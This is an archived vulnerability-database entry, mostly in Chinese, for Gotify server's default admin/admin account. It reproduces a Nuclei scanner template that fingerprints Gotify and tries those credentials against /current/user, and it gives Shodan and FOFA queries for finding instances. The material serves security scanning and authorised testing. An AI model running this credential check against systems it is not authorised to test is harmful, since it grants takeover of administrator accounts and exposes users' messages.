---
title: 'gotify-default-login: Gotify - Default Login'
cve: ''
severity: 高危
type: ''
vendor: gotify
product: server
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gotify/gotify-default-login.yaml
biupoc_url: https://poc.biu.life/ti/gtSwhHBQgEd5_uAV_XDmOC8rtcCRTXmPNnjqks7KHCKGRMtAsWuPcPBhJadzFl6Oatxh8cnjwhey8Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gotify/gotify-default-login.yaml
---

# gotify-default-login: Gotify - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gtSwhHBQgEd5_uAV_XDmOC8rtcCRTXmPNnjqks7KHCKGRMtAsWuPcPBhJadzFl6Oatxh8cnjwhey8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：server
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Gotify server creates the administrator account admin with the password admin on first start when no user exists, unless the default user settings are changed. An attacker who logs in with these credentials can read all messages, create applications and clients with new tokens, push notifications to every subscribed device and manage users.

## PoC

```yaml
id: gotify-default-login

info:
  name: Gotify - Default Login
  author: s4e-io
  severity: high
  description: |
    Gotify server creates the administrator account admin with the password admin on first start when no user exists, unless the default user settings are changed. An attacker who logs in with these credentials can read all messages, create applications and clients with new tokens, push notifications to every subscribed device and manage users.
  reference:
    - https://gotify.net/docs/install
    - https://github.com/gotify/server/blob/v3.1.1/config/config.go
    - https://github.com/gotify/server/blob/v3.1.1/database/database.go
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    vendor: gotify
    product: server
    shodan-query: http.title:"Gotify"
    fofa-query: title="Gotify"
  tags: gotify,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_any(body, "<title>Gotify", "content=\"Gotify")'
        condition: and
        internal: true

  - raw:
      - |
        GET /current/user HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"name\":\"admin\"","\"admin\":true")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4a0a00473045022100f43252e412624e429fe61911c7279e130712d640f4ca4f558c8eeb2f37188b7102200208fa94da28f5817606a464b195727d4b4f231a54f55b2e64aa1030c041b432:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gotify-default-login-gotify-default-login.yaml`](../../pocs/2026/2026_gotify-default-login-gotify-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gotify/gotify-default-login.yaml
